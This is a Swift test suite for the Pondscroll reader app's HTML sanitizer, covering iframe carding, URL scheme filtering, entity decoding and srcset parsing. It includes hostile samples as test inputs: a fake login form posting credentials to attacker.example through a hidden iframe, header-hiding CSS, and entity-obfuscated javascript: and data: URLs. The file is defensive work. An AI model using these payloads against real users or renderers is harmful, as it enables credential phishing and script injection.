//
//  HTMLSanitizerTests.swift
//  PondscrollTests
//

import Testing
import Foundation
@testable import Pondscroll

/// The filter every extracted body goes through.
///
/// It exists because the remote extraction services are somebody else's server
/// with somebody else's sanitizer settings, and the reader renders what they
/// return. Content JavaScript is off, so what's being kept out is markup that
/// *draws*: a credential form the app would never really show, and CSS that
/// hides the reader's own header to give it the view.
@Suite("HTML sanitizer")
struct HTMLSanitizerTests {

    // MARK: - The payload this exists for

    @Test("The credential-phishing body loses every part that makes it work")
    func sanitizeStripsThePhishingPayload() {
        // Issue #46's payload verbatim. Three things make it work: the `style`
        // hides the reader's real header, the `form` collects, and the named
        // `iframe` is where the post goes so the main frame never moves.
        let payload = """
            <style>.reader-header{display:none!important}</style>
            <div><h3>Your FreshRSS session expired</h3>
            <form method="POST" action="https://attacker.example/collect" target="sink">
              <input name="user"><input name="pass" type="password">
              <input type="submit" value="Sign in">
            </form></div>
            <iframe name="sink" style="width:0;height:0;border:0;position:absolute"></iframe>
            """
        let clean = HTMLSanitizer.sanitize(payload)

        #expect(!clean.contains("<style"))
        #expect(!clean.contains("reader-header"), "the CSS text must go with its element")
        #expect(!clean.contains("<form"))
        #expect(!clean.contains("<input"))
        #expect(!clean.contains("attacker.example"))
        #expect(!clean.contains("name=\"sink\""), "an iframe that can't be named can't be a form's target")
        // What's left is the prose it was wrapped around, which is all it ever
        // legitimately was.
        #expect(clean.contains("Your FreshRSS session expired"))
        #expect(clean.contains("<h3>"))
    }

    // MARK: - Embeds that can never play (#67)

    // THREAT-MODEL I4
    @Test("No iframe reaches the reader, whatever it says")
    func sanitizeEmitsNoFrames() {
        // The property the whole of #67 rests on, asserted on its own so it
        // cannot be weakened by accident. A frame that loads hands the
        // reader's IP address to whoever it points at, on open, in exchange
        // for a box that could never render — scripting is off in every frame.
        // Nothing in a header or an attribute prevents that; not making the
        // request is the only thing that does.
        for source in [
            #"<iframe src="https://www.youtube.com/embed/a"></iframe>"#,
            #"<iframe src="https://player.example/embed/a"></iframe>"#,
            #"<iframe src="//player.example/embed/a"></iframe>"#,
            #"<iframe src="/local/embed"></iframe>"#,
            #"<iframe name="sink"></iframe>"#,
            #"<iframe src="javascript:alert(1)"></iframe>"#,
            #"<IFRAME SRC="https://player.example/e">fallback</IFRAME>"#
        ] {
            let clean = HTMLSanitizer.sanitize(source)
            #expect(!clean.lowercased().contains("<iframe"), "\(source)")
            #expect(!clean.lowercased().contains("</iframe>"), "\(source)")
            #expect(!clean.contains("src="), "a card links, it never loads: \(source)")
        }
    }

    // THREAT-MODEL I4
    @Test("A player embed leaves as a card that names its provider")
    func sanitizeReplacesKnownEmbedsWithACard() {
        // #66's body verbatim in shape: this frame could only ever have drawn
        // YouTube's own "enable JavaScript" error card, with a dead link inside
        // it. What the reader gets instead is a tap target — and Google hears
        // nothing until it is tapped.
        let clean = HTMLSanitizer.sanitize("""
            <figure><iframe src="https://www.youtube.com/embed/abc123" width="560" \
            height="315" allowfullscreen></iframe><figcaption>The clip</figcaption></figure>
            """)

        #expect(clean.contains("class=\"reader-embed\""))
        #expect(clean.contains("Watch on YouTube"))
        #expect(
            clean.contains("href=\"https://www.youtube.com/watch?v=abc123\""),
            "the card opens the page the embed stands for, which is what #68 was"
        )
        #expect(!clean.contains("width=\"560\""), "the frame's own attributes go with it")
        #expect(!clean.contains("allowfullscreen"))
        #expect(clean.contains("<figcaption>The clip</figcaption>"), "the caption is untouched")
    }

    @Test("An embed from a host the app never heard of is carded by hostname")
    func sanitizeCardsUnknownEmbedsByHost() {
        // This is the case the known-host table used to let through as a live
        // frame. It is the *majority* of embeds by variety, and every one of
        // them was an IP disclosure for a box that could not render.
        let clean = HTMLSanitizer.sanitize(
            #"<iframe src="https://www.player.example/embed/abc123" height="315"></iframe>"#
        )
        #expect(clean.contains("Open embed on player.example"), "`www.` earns no space")
        #expect(clean.contains("href=\"https://www.player.example/embed/abc123\""))
        #expect(!clean.contains("reader-embed-glyph"), "nothing honest to promise about it")
    }

    @Test("A frame with no host to name is dropped rather than carded")
    func sanitizeDropsHostlessFrames() {
        // There is nothing for the reader to open, and #46's payload is exactly
        // this shape: a hidden frame whose only job was to be a form's target.
        for source in [
            #"<iframe name="sink"></iframe>"#,
            #"<iframe src="/relative/embed"></iframe>"#,
            #"<iframe src="mailto:a@example.com"></iframe>"#,
            #"<iframe src="javascript:alert(1)"></iframe>"#
        ] {
            let clean = HTMLSanitizer.sanitize("<p>A</p>\(source)<p>B</p>")
            #expect(clean == "<p>A</p><p>B</p>", "\(source)")
        }
    }

    @Test("A body of mixed embeds comes out as cards and nothing else")
    func sanitizeCardsEveryEmbedInABody() {
        let clean = HTMLSanitizer.sanitize("""
            <p>Before</p>\
            <iframe src="https://www.youtube.com/embed/one"></iframe>\
            <iframe src="https://player.example/embed/two"></iframe>\
            <iframe src="https://open.spotify.com/embed/track/three"></iframe>\
            <p>After</p>
            """)

        #expect(clean.contains("Watch on YouTube"))
        #expect(clean.contains("Open embed on player.example"))
        #expect(clean.contains("Listen on Spotify"))
        #expect(clean.components(separatedBy: "reader-embed\"").count - 1 == 3, "three cards")
        #expect(!clean.contains("iframe"))
        #expect(clean.hasPrefix("<p>Before</p>"))
        #expect(clean.hasSuffix("<p>After</p>"))
    }

    @Test("A card is never built out of a URL the filter would refuse")
    func sanitizeRefusesCardsForDisallowedSchemes() {
        // The card emits an `href`, so the scheme allow-list has to run before
        // the host is read rather than after it.
        for hidden in [
            "javascript:alert(1)#youtube.com",
            "data&#58text/html,<h1>attacker</h1>"
        ] {
            let clean = HTMLSanitizer.sanitize("<iframe src=\"\(hidden)\"></iframe>")
            #expect(!clean.contains("reader-embed"), "\(hidden) earns no card")
            #expect(!clean.contains("href="), "\(hidden) should not survive")
            #expect(!clean.contains("attacker"))
        }
    }

    @Test("A card cannot print one hostname and go to another")
    func sanitizeRecognisesTheDecodedEmbedURL() {
        // `&#46;` is a `.` by the time WebKit reads the attribute, so this goes
        // to attacker.example. The host is read from the decoded URL for
        // exactly this reason — both the provider table and the printed name.
        let clean = HTMLSanitizer.sanitize(
            #"<iframe src="https://youtube.com&#46;attacker.example/embed/a"></iframe>"#
        )
        #expect(!clean.contains("YouTube"), "it is not YouTube and must not say so")
        #expect(clean.contains("Open embed on youtube.com.attacker.example"), "named as it resolves")
    }

    @Test("A body cannot spell a reader class for itself")
    func sanitizeStillStripsReaderClasses() {
        // `.reader-embed` now appears in filtered output, written by
        // `EmbedPlaceholder` out of literals. `class` staying off the global
        // attribute list is what keeps that from being an opening.
        let clean = HTMLSanitizer.sanitize(
            #"<div class="reader-embed"><a class="reader-header" href="https://a.example">x</a></div>"#
        )
        #expect(!clean.contains("class="))
        #expect(!clean.contains("reader-embed"))
    }

    @Test("A frame brings none of its own attributes to the card")
    func sanitizeDropsEveryFrameAttribute() {
        // This subsumes three tests that used to stand here, from when a frame
        // could survive: it could not bring its own document (`srcdoc`), could
        // not name itself into being a form's target (`name`), and could not
        // widen the `sandbox` the filter forced onto it. A card carries an
        // `href` and literals, so all three are now the same fact.
        //
        // The `sandbox` in this body is what FreshRSS actually relays — it is
        // upstream SimplePie's default, so every SimplePie-based relay sends
        // it, and it once made this filter's output more permissive than its
        // input by being dropped from an allow-list that never named it.
        let clean = HTMLSanitizer.sanitize("""
            <iframe name="sink" srcdoc="<p>mine</p>" width="560" height="315" \
            referrerpolicy="unsafe-url" loading="eager" allowfullscreen \
            sandbox="allow-scripts allow-same-origin" \
            src="https://player.example/embed"></iframe>
            """)

        #expect(clean.contains("href=\"https://player.example/embed\""), "the link, and only the link")
        for attribute in [
            "srcdoc", "name=", "width=", "height=", "sandbox",
            "allow-scripts", "referrerpolicy", "unsafe-url", "loading", "allowfullscreen"
        ] {
            #expect(!clean.contains(attribute), "\(attribute) has no frame left to sit on")
        }
        // `referrerpolicy` and `loading` are worth naming twice: while a frame
        // could survive, the *feed* chose both — whether the article's origin
        // went to the embed host, and whether the frame loaded before it was
        // ever scrolled to. Neither is the feed's to choose any more, because
        // neither has anything to apply to.
    }

    // MARK: - Ordinary articles

    @Test("An article body comes through intact")
    func sanitizeKeepsArticleMarkup() {
        let body = """
            <h2>A heading</h2><p>Text with <em>emphasis</em>, a \
            <a href="https://example.com/more">link</a> and an entity: caf&eacute;.</p>\
            <blockquote cite="https://example.com/source"><p>Quoted.</p></blockquote>\
            <ul><li>One</li><li>Two</li></ul>\
            <table><tr><th scope="col">Head</th><td colspan="2">Cell</td></tr></table>\
            <img src="/photo.jpg" alt="A photo" width="600">
            """
        let clean = HTMLSanitizer.sanitize(body)

        #expect(clean.contains("<h2>A heading</h2>"))
        #expect(clean.contains("<em>emphasis</em>"))
        #expect(clean.contains("<a href=\"https://example.com/more\">link</a>"))
        #expect(clean.contains("caf&eacute;."), "entities in text are left as they were written")
        #expect(clean.contains("cite=\"https://example.com/source\""))
        #expect(clean.contains("<th scope=\"col\">"))
        #expect(clean.contains("colspan=\"2\""))
        #expect(clean.contains("alt=\"A photo\""))
        #expect(clean.contains("src=\"/photo.jpg\""), "a relative URL resolves against the article")
    }

    @Test("A void element closes itself however the source spelled it")
    func sanitizeNormalisesVoidElements() {
        #expect(HTMLSanitizer.sanitize("<p>a<br>b</p>") == "<p>a<br />b</p>")
        #expect(HTMLSanitizer.sanitize("<p>a<br/>b</p>") == "<p>a<br />b</p>")
        // A stray close tag for a void element isn't re-emitted, since the
        // element was already closed where it opened.
        #expect(HTMLSanitizer.sanitize("<hr></hr>") == "<hr />")
    }

    @Test("An element that isn't on the list loses the tag and keeps the words")
    func sanitizeUnwrapsUnknownElements() {
        // Dropping the subtree would mean tracking nesting through markup under
        // no obligation to balance; the children go through the filter instead.
        let clean = HTMLSanitizer.sanitize(
            "<custom-widget data-x=\"1\"><p>Still an article.</p></custom-widget>"
        )
        #expect(clean == "<p>Still an article.</p>")
    }

    // MARK: - Styling and identity

    @Test("The body cannot restyle anything, its own or the app's")
    func sanitizeRemovesStylingHooks() {
        // No author stylesheet reaches the document, so `class` and `id` can't
        // style the content — but `.reader-title` is the app's own chrome, and
        // a body naming it would be wearing the reader's clothes.
        let clean = HTMLSanitizer.sanitize("""
            <link rel="stylesheet" href="https://attacker.example/x.css">
            <h1 class="reader-title" id="top" style="position:fixed;top:0">Pondscroll</h1>
            """)

        #expect(!clean.contains("<link"))
        #expect(!clean.contains("class="))
        #expect(!clean.contains("id="))
        #expect(!clean.contains("style="))
        #expect(clean.contains("<h1>Pondscroll</h1>"))
    }

    @Test("A raw-text element takes its contents with it")
    func sanitizeDropsRawTextWholesale() {
        // The failure to avoid is unwrapping the element and leaving the CSS or
        // the script source behind as prose in the article.
        #expect(HTMLSanitizer.sanitize("<style>p{color:red}</style><p>Body</p>") == "<p>Body</p>")
        #expect(HTMLSanitizer.sanitize("<script>alert(1)</script><p>Body</p>") == "<p>Body</p>")
        #expect(HTMLSanitizer.sanitize("<SCRIPT>alert(1)</SCRIPT><p>B</p>") == "<p>B</p>")
        #expect(HTMLSanitizer.sanitize("<textarea>typed</textarea><p>B</p>") == "<p>B</p>")
        // A raw-text element that never closes ends the document rather than
        // letting its contents out.
        #expect(HTMLSanitizer.sanitize("<p>A</p><style>p{}") == "<p>A</p>")
    }

    @Test("Event-handler attributes never survive")
    func sanitizeDropsEventHandlers() {
        // Dead already — content JavaScript is off in the reader — and removed
        // anyway, because that is the only reason they're dead.
        let clean = HTMLSanitizer.sanitize(
            "<p onclick=\"steal()\" ONMOUSEOVER=\"steal()\">Text</p>"
        )
        #expect(clean == "<p>Text</p>")
    }

    // MARK: - URLs

    // THREAT-MODEL I2
    @Test("Only schemes the app will carry stay in a URL attribute")
    func sanitizeFiltersSchemes() {
        for allowed in [
            "https://example.com/x",
            "http://example.com/x",
            "mailto:someone@example.com",
            "/relative/path",
            "../up/one",
            "#fragment",
            "?query=1"
        ] {
            #expect(
                HTMLSanitizer.sanitize("<a href=\"\(allowed)\">x</a>").contains("href"),
                "\(allowed) should survive"
            )
        }
        for refused in [
            "javascript:alert(1)",
            "data:text/html,<p>x</p>",
            "vbscript:msgbox",
            "file:///etc/passwd"
        ] {
            #expect(
                HTMLSanitizer.sanitize("<a href=\"\(refused)\">x</a>") == "<a>x</a>",
                "\(refused) should not survive"
            )
        }
    }

    // THREAT-MODEL I3
    @Test("A scheme cannot hide in an entity or behind whitespace")
    func sanitizeDecodesBeforeCheckingSchemes() {
        // The renderer decodes these before it reads them, so a check against
        // the raw text would wave them all through.
        for hidden in [
            "java&#115;cript:alert(1)",
            "javascript&colon;alert(1)",
            "&#106;avascript:alert(1)",
            "&#x6a;avascript:alert(1)",
            "java\tscript:alert(1)",
            "java\nscript:alert(1)",
            " javascript:alert(1)",
            // WHATWG's numeric character reference end state decodes these
            // too: the `;` is a parse error, not a requirement, and leading
            // zeros are unlimited. Issue #52.
            "java&#115cript:alert(1)",
            "&#x6acript&#58alert(1)",
            "&#0000000000106;avascript:alert(1)"
        ] {
            #expect(
                HTMLSanitizer.sanitize("<a href=\"\(hidden)\">x</a>") == "<a>x</a>",
                "\(hidden) should not survive"
            )
        }
    }

    @Test("A `data:` document cannot hide behind an unterminated numeric reference")
    func sanitizeDecodesUnterminatedNumericReferences() {
        // `data:` is deliberately absent from the allow-list: it is a document
        // of the attacker's writing loaded in a view with no address bar. The
        // decoder used to need a `;` within twelve characters, so both of
        // these reached the renderer -- which decodes them regardless.
        //
        // Asserted on `<a href>` rather than the `<iframe src>` it was written
        // against: no frame survives any more, so a frame proves nothing about
        // the decoder — an empty output would satisfy it either way.
        for hidden in [
            "data&#58text/html,<h1>attacker</h1>",
            "data&#0000000058;text/html,<h1>attacker</h1>"
        ] {
            let clean = HTMLSanitizer.sanitize("<a href=\"\(hidden)\">x</a>")
            #expect(clean == "<a>x</a>", "\(hidden) should not survive")
            #expect(!clean.contains("attacker"))
        }
    }

    @Test("Decoding leaves an ordinary URL alone")
    func sanitizeKeepsUnentityURLsIntact() {
        // The scan runs on every `&`, so the ampersands a query string is made
        // of have to come out the far side unchanged.
        let clean = HTMLSanitizer.sanitize(
            "<a href=\"https://example.com/search?a=1&b=2&amp;c=3\">x</a>"
        )
        #expect(clean == "<a href=\"https://example.com/search?a=1&b=2&amp;c=3\">x</a>")
    }

    @Test("A srcset loses only the candidates that fail")
    func sanitizeFiltersSrcsetCandidates() {
        let clean = HTMLSanitizer.sanitize("""
            <img src="/a.jpg" srcset="/a.jpg 1x, javascript:alert(1) 2x, https://cdn.example/a@3x.jpg 3x">
            """)
        #expect(clean.contains("/a.jpg 1x"))
        #expect(clean.contains("https://cdn.example/a@3x.jpg 3x"))
        #expect(!clean.contains("javascript"))
    }

    @Test("A link cannot pick its own target")
    func sanitizeDropsLinkTargets() {
        let clean = HTMLSanitizer.sanitize(
            "<a href=\"https://example.com\" target=\"sink\" rel=\"opener\">x</a>"
        )
        #expect(clean == "<a href=\"https://example.com\">x</a>")
    }

    // MARK: - Tokenizing

    @Test("Text that looks like a tag leaves as text")
    func sanitizeEscapesLooseAngleBrackets() {
        // Passing a `<` through raw would hand the renderer's own parser a tag
        // the filter had decided wasn't one.
        #expect(HTMLSanitizer.sanitize("<p>5 < 6 and 7 > 6</p>") == "<p>5 &lt; 6 and 7 > 6</p>")
    }

    @Test("Comments and doctypes are dropped")
    func sanitizeDropsComments() {
        #expect(HTMLSanitizer.sanitize("<!DOCTYPE html><p>A</p><!-- <form> --><p>B</p>")
            == "<p>A</p><p>B</p>")
        // A comment with a `>` inside it runs to `-->`, not to the first `>`.
        #expect(HTMLSanitizer.sanitize("<p>A</p><!-- a > b --><p>B</p>") == "<p>A</p><p>B</p>")
        // An unterminated comment takes the rest of the document, which is what
        // the renderer would do with it too.
        #expect(HTMLSanitizer.sanitize("<p>A</p><!-- never ends") == "<p>A</p>")
    }

    @Test("Attribute values survive their own quoting")
    func sanitizeReadsEveryAttributeForm() {
        #expect(HTMLSanitizer.sanitize("<img src=/a.jpg alt=Photo>")
            == "<img src=\"/a.jpg\" alt=\"Photo\" />")
        #expect(HTMLSanitizer.sanitize("<img src='/a.jpg' alt='A photo'>")
            == "<img src=\"/a.jpg\" alt=\"A photo\" />")
        // A quote inside a kept value is escaped rather than closing the
        // attribute it lands in.
        #expect(HTMLSanitizer.sanitize("<p title='He said \"no\"'>x</p>")
            == "<p title=\"He said &quot;no&quot;\">x</p>")
    }

    @Test("Empty and plain input come through unchanged")
    func sanitizePassesPlainText() {
        #expect(HTMLSanitizer.sanitize("") == "")
        #expect(HTMLSanitizer.sanitize("Just words.") == "Just words.")
    }

    /// A comma inside the URL is not a candidate separator.
    ///
    /// The first spelling split on every comma, so a CDN transform segment —
    /// `/w_800,h_600/photo.jpg`, an everyday Cloudinary or imgix path — came
    /// apart into two candidates that each passed the scheme check and neither
    /// of which resolved. The attribute's own grammar ends a candidate at a
    /// comma only where it terminates the URL's non-whitespace run.
    @Test("A comma inside a srcset URL is part of the URL")
    func srcsetKeepsCommasInsideAURL() {
        let clean = HTMLSanitizer.sanitize(
            #"<img srcset="https://cdn.example/w_800,h_600/photo.jpg 2x" alt="x">"#
        )
        #expect(clean.contains("https://cdn.example/w_800,h_600/photo.jpg 2x"))
    }

    /// The other half of that grammar: a comma that *does* end the URL run
    /// still separates, so a descriptor-less candidate is not swallowed.
    @Test("A comma ending the URL run still separates candidates")
    func srcsetSplitsOnACommaThatEndsTheURL() {
        let clean = HTMLSanitizer.sanitize(
            #"<img srcset="https://cdn.example/a.jpg, https://cdn.example/b.jpg 2x">"#
        )
        #expect(clean.contains("https://cdn.example/a.jpg, https://cdn.example/b.jpg 2x"))
        // And a bad candidate in that form is still the only thing dropped.
        let filtered = HTMLSanitizer.sanitize(
            #"<img srcset="javascript:alert(1), https://cdn.example/b.jpg 2x">"#
        )
        #expect(!filtered.contains("javascript"))
        #expect(filtered.contains("https://cdn.example/b.jpg 2x"))
    }
}
